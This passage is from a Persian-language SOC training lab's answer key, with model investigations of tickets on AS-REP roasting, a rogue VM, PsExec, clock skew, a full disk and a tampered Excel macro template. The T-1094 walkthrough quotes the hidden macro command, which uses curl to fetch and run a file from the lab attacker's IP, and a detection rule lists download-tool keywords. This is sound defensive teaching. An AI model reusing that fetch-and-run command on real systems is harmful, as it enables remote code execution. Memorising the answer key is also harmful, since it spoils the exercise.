3. فهرست از کجا؟ ‏evidence ۳ و ۴ :
   - ‏21:31:04، ‏AS-REQ بدون pre-auth برای `svc-legacy` با RC4. همان AS-REP roasting ‏BASE-03. ‏`IpAddress ::ffff:10.10.99.5` شکل IPv4-mapped است که در 4768 رایج است. alert ‏100301 در صف بود.
   - ‏21:52:29، ‏logon موفق `svc-legacy` از 10.10.99.5. یعنی hash آفلاین crack شده.
   - همان ثانیه، ‏LDAP به DC01 با 1.9 MB پاسخ. یک dump فهرست کاربران.
   - ‏21:55:02 spray شروع می‌شود. سه دقیقه بعد از dump.
4. موفقیت : ‏`n.jafari` در 22:47:31. همان حساب ضعیف BASE-04 که cleanup نشد.
5. بعد از موفقیت تا 22:50 : فقط یک session یک‌ثانیه‌ای (evidence ۵). کافی نیست. ادامه را باید پایید.

جواب سؤال 2 : honeytoken این‌جا ثابت نمی‌کند که مهاجم «svc-backup-old» را هدف گرفته. ثابت می‌کند فهرست spray از خود AD آمده، نه از حدس یا OSINT. این دقیقاً همان چیزی است که evidence ۳ و ۴ با LDAP نشان می‌دهند. honeytoken یک شاهد مستقل برای enumeration است.

‏verdict ‏: True Positive. ‏severity ‏P1 : دو حساب دامنه در دست مهاجم، یکی از آن‌ها (`svc-legacy`) حساب سرویس، و مهاجم روی DC01 فعال است.

زنجیره :

| زمان | قدم | ATT&CK v20.1 |
|---|---|---|
| 21:31:04 | ‏AS-REP roasting ‏svc-legacy | ‏T1558.004 |
| 21:31 تا 21:52 | ‏crack آفلاین (استنباط، در log نیست) | ‏T1110.002 |
| 21:52:29 | ‏logon با svc-legacy | ‏T1078.002 |
| 21:52:29 | ‏LDAP، فهرست کاربران | ‏T1087.002 |
| 21:55 تا 22:46 | ‏password spray روی SMB ‏DC01 | ‏T1110.003 |
| 22:47:31 | ‏logon با n.jafari | ‏T1078.002 |

‏containment و escalate :

- ‏escalate فوری به b.tehrani، تلفنی، نه فقط ticket. ‏P1 شب.
- پیشنهاد اجرایی برای Tier 2، به ترتیب : غیرفعال کردن `n.jafari` و `svc-legacy`؛ فعال کردن pre-auth روی `svc-legacy` (یا حذف آن اگر کاربرد ندارد)؛ بلاک 10.10.99.5 روی MikroTik.
- ‏Tier 1 خودش حساب را غیرفعال نمی‌کند. ماتریس L1-01.
- ‏BASE-04 ‏cleanup و BASE-03 cleanup را به‌عنوان یافته‌ی ریشه‌ای ثبت کن : دو حساب ضعیف «آموزشی» در دامنه ماندند.

تا صبح چه چیزی را بپایی :

```text
data.win.eventdata.targetUserName:(n.jafari or svc-legacy) and data.win.system.eventID:(4624 or 4648 or 4672 or 4768 or 4769 or 5140)
data.win.eventdata.ipAddress:10.10.99.5 or data.srcip:10.10.99.5
```

و Zeek در SO برای هر اتصال 10.10.99.5 به 445 و 389.
اگر این query را تا صبح هر 15 دقیقه می‌زدی، 4624 ساعت 23:13:58 را می‌دیدی. ‏100401 آن را نگرفت، چون بیش از یک ساعت از 100400 گذشته بود. این همان راهی است که به T-1094 رسید.

‏detection : همه‌ی قطعه‌ها alert داشتند : 100301، 100400، 100307، 100401. چیزی که نبود، همبستگی و برداشتن به‌موقع 100301 بود.
پیشنهادها :

- ‏100301 در شب به‌عنوان P2 با escalate خودکار، چون حمله‌ی Kerberos روی DC است.
- ‏rule ‏101825 در `L1-08-wazuh-rules.xml` : ‏honeytoken برای 4625 و 4771 هم، نه فقط 4768، 4769، 4624 و 4776. اگر spray با Kerberos بود، ‏100307 ساکت می‌ماند.
- پنجره‌ی 100401 بعد از spray، 24 ساعت، نه یک ساعت.

درس :
‏junior ‏alert با بالاترین level را برمی‌دارد و روی honeytoken تمرکز می‌کند، انگار حمله فقط به همان حساب بود.
‏senior اول همه‌ی alert‌های همان منبع در چند ساعت گذشته را کنار هم می‌گذارد. ‏100301 ساعت 21:31 کلید ماجرا بود.
درس در یک خط : honeytoken می‌گوید «کسی فهرست را دارد»؛ سؤال بعدی همیشه این است که با چه حسابی آن فهرست را گرفت.

### پاسخ T-1090 : ‏login به MikroTik از یک IP ناشناس

قدم‌های بررسی :

1. ‏10.10.10.213 در inventory نیست و LAN ‏DHCP ندارد. یعنی کسی IP را دستی گذاشته.
2. ‏MAC در ARP ‏MikroTik : ‏`BC:24:11:3E:7C:D2` (evidence ۲). پیشوند `BC:24:11` ‏OUI ثبت‌شده‌ی Proxmox است و پیش‌فرض MAC کارت‌های VM. یعنی یک VM روی همین host.
3. کدام VM؟ ‏Proxmox (evidence ۵) : ‏VM ‏199 ‏(attacker) از 15:58:12 یک کارت دوم روی vmbr1 دارد، با همین MAC.
4. یعنی ماشین attacker از segment ایزوله بیرون آمده و مستقیم در LAN نشسته. ‏MikroTik دیگر بین او و LAN نیست.
5. رفتار : ‏16:03 تا 16:09، ‏scan کامل LAN (evidence ۳). ‏16:20 brute force ‏SSH روی router. ‏16:21 ورود با `admin`. بعد تغییر یک rule ‏firewall و ساخت کاربر `sysadm` با گروه full.

جواب سؤال 1 : ‏10.10.10.213 همان VM مهاجم (VM 199) است، با کارت دوم روی LAN. سه شاهد مستقل : ‏MAC در ARP ‏MikroTik، ‏`qm config 199` و task log ‏Proxmox با زمان 5 دقیقه قبل از اولین ترافیک.

‏verdict ‏: True Positive. ‏severity ‏P1 : کنترل کامل router داخلی، یک حساب پنهان روی آن، و شکستن مرز segment.
در lab، «مهاجم» خودت هستی. در یک مشتری، همین شکل یعنی یک دستگاه ناشناس در LAN، یا کسی با دسترسی به hypervisor. آن حالت از این هم جدی‌تر است.

زنجیره :

| زمان | قدم | ATT&CK v20.1 |
|---|---|---|
| 15:58:12 | کارت شبکه‌ی دوم روی LAN | دسترسی به hypervisor؛ در مشتری : دستگاه rogue |
| 16:03 تا 16:09 | ‏scan ‏LAN | ‏T1046 |
| 16:20 | ‏brute force ‏SSH روی admin | ‏T1110.001 |
| 16:21 | ‏login با حساب پیش‌فرض admin | ‏T1078.001 Default Accounts، T1021.004 SSH |
| 16:22 | تغییر firewall روی router | ‏T1686.002 Disable or Modify System Firewall: Network Device Firewall ‏(TA0112) |
| 16:23 | کاربر sysadm | ‏T1136.001 Local Account |

جواب سؤال 3 : نمی‌دانی کدام rule عوض شد و به چه. خط log ‏MikroTik فقط می‌گوید «changed». نمی‌دانی scheduler، script یا service دیگری هم عوض شده یا نه. این را فقط مقایسه‌ی `/export` فعلی با export ‏as-built ‏(hash ‏5c2a9d17e0f4b8a3) نشان می‌دهد.

‏containment، به ترتیب :

1. ‏Tier 1 : ‏escalate فوری، ‏P1. تغییر روی MikroTik و Proxmox در اختیار تو نیست.
2. مالک lab یا Tier 2 : جدا کردن VM ‏199 از LAN : `qm set 199 --delete net1`، یا `qm stop 199` اگر کار جاری‌اش مهم نیست. قبل از آن، اگر memory لازم است، `qm snapshot 199 post_t1090 --vmstate 1`.
3. ‏MikroTik : ‏`/export file=t1090-now` برای evidence، بعد مقایسه با as-built.
4. حذف `sysadm`، عوض کردن password ‏admin، و تغییر نام حساب admin.
5. بازگرداندن rule تغییرکرده از as-built.
6. ‏`/system scheduler print`، `/system script print`، `/ip service print`، `/file print` برای persistence روی router.
7. محدود کردن SSH و winbox به host‌های مدیریت : `/ip service set ssh address=10.10.10.30/32` (مقدار نمونه؛ host مدیریت خودت را بگذار).

جواب سؤال 5 : ‏101209 فقط وقتی fire می‌کند که منبع در 10.10.99.0/24 باشد. فرض پنهان rule این بود که مهاجم همیشه از segment خودش می‌آید. مهاجم با یک کارت دوم این فرض را دور زد.

‏detection که باید می‌گرفت :

- ‏rule ‏101805 در `L1-08-wazuh-rules.xml` : هر login موفق router از IP ای که در list ‏`l108-mgmt-hosts` نیست، level 12. این با allowlist کار می‌کند، نه با blocklist.
- ردیف 1 چک‌لیست هفتگی as-built (کارت‌های VM) دقیقاً این را می‌گرفت. این هفته اجرا نشده بود.
- یک alert روی هر MAC تازه در LAN. با Zeek ‏known_hosts یا با یک اسکریپت کوچک روی ARP ‏MikroTik. این در بخش 7 به‌عنوان افزوده آمده.

درس :
‏junior می‌گوید «IP داخلی است، پس احتمالاً یک admin» و دنبال صاحبش در chat می‌گردد.
‏senior اول MAC را از ARP می‌گیرد، OUI را می‌خواند و آن را تا خود VM یا پورت switch دنبال می‌کند.
درس در یک خط : IP را هر کس می‌تواند بگذارد؛ MAC و پورت فیزیکی یا مجازی، دستگاه را نشان می‌دهند.

### پاسخ T-1091 : ‏PsExec روی EX01

قدم‌های بررسی :

1. اول بفهم چه داری. EX01 هیچ event ‏Sysmon و هیچ 4688 در 30 روز ندارد (evidence ۲). یعنی process tree روی EX01 وجود ندارد. این یک یافته است، نه یک خطای query.
2. چرا؟ EX01 در `OU=Servers` است (evidence ۵). ‏GPO ‏Sysmon در L1-03 فقط به `OU=Workstations` و `OU=Domain Controllers` لینک شد. روی `OU=Servers` فقط Default Domain Policy می‌رسد، پس هیچ GPO ‏audit ای هم 4688 را روشن نکرده. EX01 در L1-04 اضافه شد و هیچ‌کس GPO‌ها را گسترش نداد.
3. سمت مبدأ را بخوان، که Sysmon دارد : ‏WS01، ‏PsExec64 با `-s cmd.exe /c "iisreset /noforce"` توسط `t0.admin` (evidence ۴). ‏OriginalFileName ‏`psexec.c` شکل معمول PsExec از Sysinternals است.
4. همبستگی زمانی : ‏14:01:58 روی WS01، 14:02:00 ‏logon روی EX01، 14:02:01 سرویس، 14:02:12 logoff. با یک دستور کوتاه جور است.
5. انگیزه : ‏HD-4471 ساعت 13:40، OWA صفحه‌ی سفید. ‏`iisreset` پاسخ رایج admin است.
6. تأیید خارج از کانال : تلفن به t0.admin.
7. چیزی که می‌توانی از EX01 بخواهی (L2، از راه دور) : ‏System ‏7036 برای W3SVC و PSEXESVC. اگر W3SVC حدود 14:02 stop و start شده، با iisreset جور است.

جواب به b.tehrani (سؤال 1) :

```text
T-1091 / 61138 PSEXESVC on EX01:
- Who/from where: CORP\t0.admin, from WS01 (console logon 13:52:10), PsExec64.exe at 14:01:58, Kerberos logon on EX01 14:02:00-14:02:12.
- What was REQUESTED: cmd.exe /c "iisreset /noforce" (Sysmon 1 on WS01). Context: HD-4471 (OWA blank page, 13:40).
- What RAN on EX01: cannot be shown. EX01 has no Sysmon and no 4688 (OU=Servers, no Sysmon/audit GPO). Only indirect: please pull System 7036 on EX01 14:01-14:03.
- Confidence: medium. Phone confirmation with t0.admin pending.
- Findings: EX01 telemetry gap since L1-04; Tier 0 account used interactively on WS01.
```

چه چیزی را نمی‌توانی ادعا کنی : این‌که روی EX01 فقط iisreset اجرا شد. PsExec سرویسی است که هر چیزی را با SYSTEM اجرا می‌کند. فقط درخواست را می‌بینی، نه اجرا را.

‏verdict برای PsExec ‏: Benign True Positive، با اطمینان متوسط، بعد از تأیید t0.admin. اگر t0.admin تأیید نکرد : TP و P1، چون حساب Domain Admin است.

یافته‌های جانبی، به ترتیب اهمیت (سؤال 3) :

1. ‏Tier 0 روی Tier 2 : ‏Domain Admin با logon نوع 2 روی WS01، همان workstation که در T-1070 ‏(18 دسامبر) آلوده بود و 19 دسامبر از نو ساخته شد. یک workstation کاربر هر روز دوباره در معرض phishing است. هر بدافزاری روی WS01 در آن ساعت می‌توانست credential او را از حافظه بگیرد. ‏tiering ‏BASE-03.
2. ‏EX01 کور است : بدون Sysmon، بدون 4688، بدون 4697. ‏Exchange هدف پرتکرار حمله است.
3. ‏PsExec از `Downloads` اجرا شده : ‏binary از کجا آمده؟ ‏hash را با نسخه‌ی رسمی Sysinternals مقایسه کن. ابزار admin باید از یک مسیر کنترل‌شده بیاید.

جواب سؤال 4 : ‏silence check ‏L1-02 فقط منبع‌های فهرستش را می‌پاید. ‏SOURCES هیچ ردیفی برای EX01 ندارد، نه agent، نه Sysmon. ‏health check ‏L1-03 هم canary را فقط روی host‌های L1-03 اجرا می‌کند. یعنی EX01 هیچ‌وقت «ساکت» دیده نشد، چون هیچ‌وقت انتظاری از آن ثبت نشد.

اقدام :

- پاسخ به b.tehrani تا 16:00 با همین محدودیت‌ها.
- درخواست رفع ریشه : لینک GPO ‏`L1-03-Sysmon-Deploy` و یک baseline ‏audit سرور (شامل 4688 با command line و 4697) به `OU=Servers`؛ افزودن EX01 به silence check (جدول بخش 7)؛ افزودن canary ‏EX01 به health check.
- درخواست برای t0.admin : کار admin از یک PAW یا jump host، نه از workstation کاربر. عضویت در گروه `Protected Users` بعد از تست.

‏detection : ‏rule ‏101835 در `L1-08-wazuh-rules.xml` : ‏7045 با نام PSEXESVC، level 8. محدودیت : ‏PsExec با `-r` نام سرویس را عوض می‌کند. با Sysmon روی EX01، named pipe‌های PsExec (Sysmon 17 و 18) و child process سرویس شاهد بهتری‌اند.

درس :
‏junior می‌گوید «Sysmon نیست، پس نمی‌شود فهمید» و ticket را باز می‌گذارد، یا از روی command line ‏WS01 با اطمینان می‌گوید روی EX01 فقط iisreset اجرا شد.
‏senior اول می‌پرسد این host از کی و چرا telemetry ندارد، از سمت مبدأ تا جایی که می‌شود ثابت می‌کند، و مرز «درخواست شد» و «اجرا شد» را صریح می‌نویسد.
درس در یک خط : «نمی‌دانم چون داده نیست» یک جواب درست است، به شرطی که بگویی چرا داده نیست و کی درست می‌شود.

### پاسخ T-1092 : ‏canary ‏SO گم شد

قدم‌های بررسی :

1. ‏canary واقعاً در SO هست. با همان source port ‏50733 (evidence ۳). فقط زمانش 08:15:29 است، یعنی 28 دقیقه و 41 ثانیه **قبل** از اجرای curl در 08:44:10.
2. یک alert نمی‌تواند قبل از علتش ثبت شود. پس یکی از دو ساعت اشتباه است.
3. ساعت کدام درست است؟ ‏Wazuh دو ساعت دارد : ساعت WS01 ‏(UtcTime) و ساعت manager ‏(timestamp). این دو 0.6 ثانیه با هم فاصله دارند (evidence ۱). دو ساعت مستقل هم‌نظرند.
4. ‏so01 : ‏`date` ‏28 دقیقه و 28 ثانیه عقب از SRV-LNX01. ‏chrony می‌گوید 1708 ثانیه کند (evidence ۴).
5. چرا؟ ‏Proxmox (evidence ۵) : ‏so01 در 20:49:31 یکشنبه به snapshot ای با RAM برگشت که در 20:02:14 گرفته شده بود. ‏VM با ساعت داخل همان RAM ادامه داد. اختلاف لحظه‌ی rollback : ‏47 دقیقه و 17 ثانیه.
6. چرا chrony هنوز درستش نکرده؟ ‏chrony با `makestep 1 3`، پیش‌فرض رایج، فقط در سه به‌روزرسانی اول بعد از شروع خودش ساعت را یک‌باره جابه‌جا می‌کند. بعد از آن فقط آرام slew می‌کند. ‏chronyd بعد از برگشت RAM ‏restart نشده بود، پس «شروع» نبود. ‏offset از 2837 ثانیه در یکشنبه شب به حدود 1708 ثانیه رسیده.
یک نکته‌ی صادقانه : سقف پیش‌فرض نرخ slew در chrony بالاست (`maxslewrate`، حدود 83000 ppm). با آن سقف، 2837 ثانیه در حدود ده ساعت جبران می‌شد. این‌جا کندتر بوده. سرعت واقعی به نسخه، تنظیمات و رفتار ساعت مجازی بعد از restore بستگی دارد و در بخش 9 آمده. درس L1 عوض نمی‌شود : slew به‌جای step یعنی ساعت‌ها با ساعت غلط کار کردن.

جواب سؤال 1 : ‏canary در Alerts بود، ولی با زمان 08:15. فیلتر «Last 15 minutes» آن را بیرون گذاشت.

ریشه : ‏rollback ‏VM ‏so01 به snapshot با RAM، و chrony که بعد از آن فقط slew می‌کند. Sensor سالم است و بسته‌ای گم نشده.
‏ATT&CK : هیچ.

‏verdict ‏: حادثه‌ی امنیتی نیست. یافته‌ی عملیاتی واقعی : ساعت sensor غلط است.

اثر (سؤال 3) :

- هر داده‌ی SO از یکشنبه 20:49:31 تا رفع، با زمانی بین 47 و 28 دقیقه عقب ثبت شده. هر pivot بین Wazuh و SO با پنجره‌ی زمانی کوتاه، در این بازه چیزی پیدا نمی‌کند.
- ‏Zeek و Suricata هر دو با ساعت so01 کار می‌کنند. پس داخل SO همه‌چیز با هم سازگار است. فقط با دنیای بیرون ناسازگار است.
- ‏PCAP همان مشکل را دارد.
- در ticket‌های این بازه، offset را بنویس. داده‌ی ذخیره‌شده را «اصلاح» نکن. ‏timeline با یک ستون «SO offset» ساخته می‌شود.
- فرض این فصل : رفع با `chronyc makestep` دوشنبه حدود 09:30 انجام شد. پس T-1087 و T-1088 ‏(10:21) بعد از رفع بودند و اثر نگرفتند.

رفع فوری :

```bash
# so01، root. اول وضعیت را برای ticket ثبت کن، بعد step.
chronyc tracking | tee /root/t1092-before.txt
chronyc makestep
chronyc tracking | grep -E 'System time|Leap status'
date -u +%FT%T
```

‏`chronyc makestep` ساعت را یک‌باره جابه‌جا می‌کند. ‏System time باید زیر یک ثانیه شود. بعد canary را دوباره اجرا کن : alert باید در همان دقیقه‌ی curl ثبت شود.

رفع ماندگار :

- ‏snapshot با RAM برای VM‌های زیرساخت نه. ‏snapshot با VM خاموش، همان روش `L1-03-pve-snapshots.sh`. بعد از boot، chrony در سه به‌روزرسانی اول step می‌کند.
- اگر rollback با RAM لازم شد، بعدش `chronyc makestep` جزو runbook است.
- ردیف جدید health check : زمان canary در SO منهای زمان همان curl در Wazuh، کمتر از 2 ثانیه.
- اسکریپت `L1-08-clock-skew-check.py` برای host‌هایی که Wazuh می‌بیند. ‏so01 agent ‏Wazuh ندارد، پس آن را با همین canary می‌پایی.

جواب سؤال 5 : نه. ‏Suricata سالم است. restart هیچ چیز را درست نمی‌کند، و چند ثانیه ترافیک را از دست می‌دهی. اول ثابت کن چه چیزی خراب است.

‏detection : هیچ‌کدام از check‌ها زمان را با منبع دیگر مقایسه نمی‌کرد. ‏`so-status` سلامت سرویس را می‌پاید، نه درستی ساعت را.

درس :
‏junior می‌بیند «در 15 دقیقه‌ی اخیر نیست» و sensor را restart می‌کند.
‏senior اول بازه را باز می‌کند، همان flow را با source port پیدا می‌کند و زمان دو منبع را کنار هم می‌گذارد.
درس در یک خط : «داده نیست» را با پنجره‌ی بزرگ‌تر و یک کلید یکتا ثابت کن، نه با پنجره‌ی زمانی‌ای که به ساعت دیگران اعتماد می‌کند.

### پاسخ T-1093 : ‏SRV-LNX01 ساکت است ولی Active

قدم‌های بررسی :

1. ‏Active فقط یعنی keepalive می‌رسد (evidence ۳). یعنی process agent زنده است و شبکه کار می‌کند. چیزی درباره‌ی این‌که agent چیزی برای فرستادن دارد نمی‌گوید.
2. تنها alert‌های بعد از 23:47 قاعده‌ی 531 هستند : partition ریشه 100 درصد (evidence ۲). یعنی سیستم خودش ساعت 23:52 گفت، با level 7، زیر آستانه‌ی صف.
3. روی host : ریشه پر است، 37G در `/var/tmp/pcap-t1089` (evidence ۴).
4. چه کسی؟ ‏sudo ساعت 22:58:03 : ‏`r.hosseini` با rsync کل پوشه‌ی PCAP ‏so01 را به SRV-LNX01 کپی کرد، برای T-1089.
5. اثرها :
   - ‏auditd در 23:47:09 ثبت را متوقف کرد. پیش‌فرض `disk_full_action` در auditd، ‏`SUSPEND` است : daemon زنده می‌ماند، ولی چیزی روی دیسک نمی‌نویسد. آخرین رکورد audit همان 23:47:09.
   - ‏agent ‏Wazuh روی SRV-LNX01 از audit.log و auth.log می‌خواند. وقتی چیزی نوشته نمی‌شود، چیزی هم برای فرستادن نیست.
   - ‏cron ‏silence check روی همین host بود. آخرین گزارشی که رسید مال 23:45 است. اجراهای 00:00 به بعد، روی دیسک پر، گزارشی نساختند یا نفرستادند.
6. ‏VG ‏48G فضای آزاد دارد (evidence ۴). نصب پیش‌فرض Ubuntu همه‌ی VG را به LV ریشه نمی‌دهد.

‏verdict ‏: حادثه‌ی امنیتی نیست. یافته‌ی عملیاتی : منبع log کور بوده، از 23:47:09 تا رفع.

ریشه : یک کپی بزرگ PCAP بدون چک فضا، روی partition ریشه‌ی همان host که هم منبع log است و هم ناظر بقیه.

جواب سؤال 3، دو دلیل :

1. ناظر روی همان host ناظر بود. silence check روی SRV-LNX01 اجرا می‌شد. وقتی SRV-LNX01 خوابید، ناظر هم خوابید. هیچ‌کس متوجه نبودِ گزارش نشد، چون نبودن یک گزارش خودش alert نمی‌دهد.
2. ‏531 با level 7 زیر آستانه‌ی صف (10) بود. سیستم خبر داد، ولی به جایی که کسی نگاه نمی‌کرد.

رفع، به ترتیب (سؤال 4) :

1. قبل از هر پاک کردن : این PCAP شاهد T-1089 است. ‏`rm` نکن.
2. کمی فضا به ریشه بده، از فضای آزاد VG. سریع‌ترین راه بدون پاک کردن چیزی :

```bash
# SRV-LNX01، root. ext4 پیش‌فرض Ubuntu؛ -r فایل‌سیستم را هم بزرگ می‌کند.
lvextend -r -L +6G /dev/ubuntu-vg/ubuntu-lv
df -h /
```

‏LVM قبل از تغییر یک backup متادیتا در `/etc/lvm` می‌نویسد. روی ریشه‌ی پر ممکن است این نوشتن خطا بدهد. رفتار دقیق را در بخش 9 ببین.

3. ‏PCAP را به یک LV جدا برای case‌ها ببر. ترتیب : اول hash در مبدأ، بعد کپی، بعد چک hash در مقصد، و فقط بعد از تطابق، پاک کردن مبدأ :

```bash
lvcreate -L 40G -n cases ubuntu-vg && mkfs.ext4 -m 0 /dev/ubuntu-vg/cases
mkdir -p /cases && mount /dev/ubuntu-vg/cases /cases && mkdir -p /cases/T-1089/pcap
cd /var/tmp/pcap-t1089 && find . -type f -exec sha256sum {} + > /cases/T-1089/pcap-source.sha256
rsync -a /var/tmp/pcap-t1089/ /cases/T-1089/pcap/
cd /cases/T-1089/pcap && sha256sum -c --quiet ../pcap-source.sha256 && echo HASH-OK
# فقط بعد از HASH-OK :
rm -rf /var/tmp/pcap-t1089
```

‏6G و 40G با هم زیر 48G آزاد VG است. ‏mount را در `/etc/fstab` هم ثبت کن.
‏hash، مسیر جدید و زمان انتقال را در ticket ‏T-1089 بنویس. این زنجیره‌ی نگهداری evidence است.

4. ‏auditd را از حالت suspend بیرون بیاور. روی auditd نسخه‌های اخیر : `auditctl --signal resume`. اگر این گزینه در نسخه‌ی تو نیست، `service auditd restart`. ‏auditd در systemd معمولاً `RefuseManualStop` دارد و `systemctl restart` را رد می‌کند.
5. تأیید : یک رکورد تازه در audit.log، و یک alert ‏100200 تازه در Wazuh. ‏silence check از manager دوباره : SRV-LNX01 ‏OK.

قدمی که با عجله خراب می‌شود : پاک کردن PCAP برای آزاد کردن فضا. هم شاهد T-1089 را از بین می‌برد، هم ثبت‌نشده.

پنجره‌ی کور (سؤال 5) : ‏2026-12-22 23:47:09 تا رفع، حدود 04:05 چهارشنبه.
در این پنجره auditd ‏SRV-LNX01 هیچ چیزی ثبت نکرد. این بخش برای همیشه رفته است.
بررسی گذشته‌نگر از منبع‌های دیگر، مثل L1-02 :

```text
SO, Hunt, 23:40 - 04:10 :  destination.ip:10.10.10.30 AND NOT source.ip:10.10.10.50 | groupby source.ip destination.port
Wazuh, same window      :  full_log:"10.10.10.30" and (rule.groups:mikrotik or rule.groups:opnsense)
```

اگر نتیجه فقط ترافیک عادی بود، در ticket بنویس : «no evidence of access to SRV-LNX01 in the blind window from network sources; host-level audit for this window is lost».

‏detection که باید می‌گرفت :

- ‏rule ‏101810 : ‏df ‏90 درصد یا بیشتر، level 10. هشدار قبل از پر شدن.
- ‏rule ‏101811 : فرزند 531 با level 12. پر شدن کامل یک منبع log، alert صف است.
- ‏silence check از manager اجرا شود، نه از یکی از منبع‌ها.
- ‏PCAP و case‌ها روی partition جدا. ریشه‌ی سیستم هیچ‌وقت محل داده‌ی تحقیق نیست.

درس :
‏junior می‌بیند agent ‏Active است و نتیجه می‌گیرد «مشکل از manager است» یا فقط فضا را با پاک کردن آزاد می‌کند.
‏senior اول آخرین event واقعی را پیدا می‌کند، علت را تا یک فرمان مشخص دنبال می‌کند، و قبل از پاک کردن می‌پرسد این فایل شاهد چیست.
درس در یک خط : Active یعنی زنده، نه بینا؛ و کسی که ناظر را روی همان host می‌گذارد، با اولین خرابی هر دو را از دست می‌دهد.

### پاسخ T-1094 : ‏Excel که cmd.exe ساخت

قدم‌های بررسی :

1. ‏KB را با event خام مقایسه کن، نه با ستون جدول. ‏KB می‌گوید command line دقیقاً `cmd.exe /c net use P: \\DC01\Payroll$ /persistent:no` است. event خام بعد از آن یک ردیف طولانی فاصله و بعد `& curl.exe -s http://10.10.99.5:8080/p.txt -o %TEMP%\p.cmd & %TEMP%\p.cmd` دارد (evidence ۲).
2. فاصله‌های طولانی عمدی است : ستون بریده‌شده‌ی dashboard فقط قسمت سالم را نشان می‌دهد.
3. ‏child‌ها : ‏curl فایل را گرفت، بعد PowerShell پنهان با `-enc` و cradle دانلود از همان IP (evidence ۳). کد اجرا شد.
4. فایل template عوض شده : ‏LastWriteTime ‏2026-12-22 23:14:05 و hash ‏`C93E…` به‌جای `7A1F…` ‏KB (evidence ۴ و ۱).
5. چه کسی؟ ‏23:13:58 ‏logon ‏`n.jafari` از 10.10.99.5 روی DC01، و 23:14:20 logoff (evidence ۵). هفت ثانیه بعد از logon فایل عوض شد. ‏5145 فعال نیست، پس این همبستگی زمانی است، نه اثبات مستقیم. ولی تنها logon از IP مهاجم در آن بازه همین است.
6. چطور ممکن شد؟ ‏`Everyone Full` روی share و `Domain Users Modify` روی پوشه‌ی Templates. هر حساب دامنه، از جمله n.jafari، می‌توانست template را عوض کند.
7. ‏trusted location : ‏GPO پوشه را trusted کرده، پس macro بدون هیچ هشداری اجرا شد. MotW هم ندارد، چون از share داخلی آمده.

جواب سؤال 1 : ‏KB یک command line و یک hash دارد. هر دو با امروز فرق دارند. یعنی رفتار شبیه است ولی چیز دیگری است.

‏verdict ‏: True Positive. ‏severity ‏P1.

زنجیره‌ی کامل :

| زمان | قدم | ATT&CK v20.1 |
|---|---|---|
| 22 دسامبر 21:31 تا 22:47 | ‏AS-REP roasting، LDAP، spray، n.jafari (T-1089) | ‏T1558.004، T1087.002، T1110.003، T1078.002 |
| 22 دسامبر 23:13:58 | ‏logon ‏n.jafari به share | ‏T1021.002 SMB/Windows Admin Shares |
| 22 دسامبر 23:14:05 | ‏macro در template مشترک عوض شد | ‏T1080 Taint Shared Content |
| 23 دسامبر 05:41:27 | ‏m.ahmadi فایل را باز کرد | ‏T1204.002 Malicious File |
| 05:41:27 | ‏macro ‏VBA، ‏cmd | ‏T1059.005 Visual Basic، T1059.003 Windows Command Shell |
| 05:41:28 | ‏curl | ‏T1105 Ingress Tool Transfer |
| 05:41:28 | ‏PowerShell پنهان و رمزشده | ‏T1059.001، T1027.010، T1564.003 |
| 05:41:30 | ‏download و اجرای s2.ps1 | ‏T1105، T1071.001 |

‏containment در اختیار تو :

- ‏isolate ‏WS01 همین الان با `L1-07-Set-HostIsolation.ps1`.
- ‏escalate تلفنی به b.tehrani، ‏P1، و merge با T-1089.

پیشنهاد فوری برای Tier 2 :

- ‏template آلوده را به case منتقل کن (نه حذف) و نسخه‌ی سالم را از پشتیبان برگردان. hash باید `7A1F…` شود.
- تا آن موقع، trusted location ‏Finance را از GPO بردار یا پوشه را فقط‌خواندنی کن. هر کس دیگری فایل را باز کند، همین می‌شود.
- ‏n.jafari غیرفعال، اگر از دیشب نشده. (اگر T-1089 درست بسته شده بود، این logon ساعت 23:13 اتفاق نمی‌افتاد.)
- ‏Sysmon 1 برای `Payroll_Export.xlsm` روی همه‌ی host‌ها از 23:14 دیشب : چه کسی دیگر بازش کرد؟

جواب سؤال 4، ریسک بزرگ‌تر : در T-1091 دیدی `t0.admin`، یک Domain Admin، دیروز 13:52 روی همین WS01 ‏logon نوع 2 داشت.
اگر session او هنوز باز است، یا credential اش در حافظه‌ی WS01 مانده، کدی که امروز روی WS01 با m.ahmadi اجرا شده و می‌تواند به SYSTEM برسد، به credential ‏Domain Admin نزدیک است.
این را صریح در escalate بنویس :

```text
WS01 had an interactive Domain Admin logon (t0.admin) on 2026-12-22 13:52 (T-1091). Check active sessions on WS01 now
(WS01 is isolated: use the Proxmox console, `query user`), treat t0.admin as potentially exposed, plan password reset from a clean host.
```

این تصمیم با Tier 2 و incident lead است. وظیفه‌ی تو این است که این ربط را ببینی و بگویی.

‏detection که باید می‌گرفت :

- ‏rule ‏101820 در `L1-08-wazuh-rules.xml` : فرزند 101700، وقتی command line ‏Office-child یکی از این‌ها را دارد : `curl`، `bitsadmin`، `certutil`، URL، ‏`%TEMP%`، ‏AppData\Local\Temp، یا ردیف طولانی فاصله. level 14.
- ‏FIM روی template‌های trusted : ‏syscheck ‏Wazuh روی `C:\Shares\Finance\Templates` با `whodata`، که هم تغییر و هم حساب تغییردهنده را ثبت می‌کند.
- ‏5145 روی share‌های حساس.
- ‏ACL : ‏Templates فقط برای یک گروه کوچک Finance قابل‌نوشتن، و share بدون `Everyone Full`.

‏KB-SOC-017 چطور باید نوشته می‌شد :

- ‏command line کامل و دقیق، و hash آن. مقایسه‌ی برابری کامل، نه «شبیه است».
- ‏hash فایل template، با دستور چک آن.
- ‏parent و مسیر دقیق فایل در parentCommandLine.
- تاریخ انقضا و مالک.
- یک خط صریح : «اگر هر کدام فرق دارد، این KB معتبر نیست و ticket عادی triage می‌شود.»

درس :
‏junior عنوان alert و KB را کنار هم می‌گذارد، شکل را یکی می‌بیند و با ارجاع به KB می‌بندد.
‏senior اول event خام کامل را با KB مقایسه می‌کند، بعد alert‌های دیگر همان host در همان دقیقه را، و بعد ticket‌های دیروز را.
درس در یک خط : یک BTP شناخته‌شده بهترین پوشش مهاجم است؛ KB باید با مقادیر دقیق نوشته شود تا تفاوت را بگیرد، نه با شکل کلی.

## 6. پاسخ‌نامه‌ی مصاحبه

هر جواب چهار قسمت دارد : جواب نمونه، چیزی که مصاحبه‌گر می‌سنجد، یک جواب ضعیف، و یک سؤال ادامه.
جواب نمونه کوتاه است. در مصاحبه، کوتاه و به ترتیب بهتر از کامل و پراکنده است.

### ‏I1 : ‏PowerShell رمزشده از Task Scheduler

جواب نمونه :

- نمی‌بندم، چون «IT است» یک ادعاست، نه evidence.
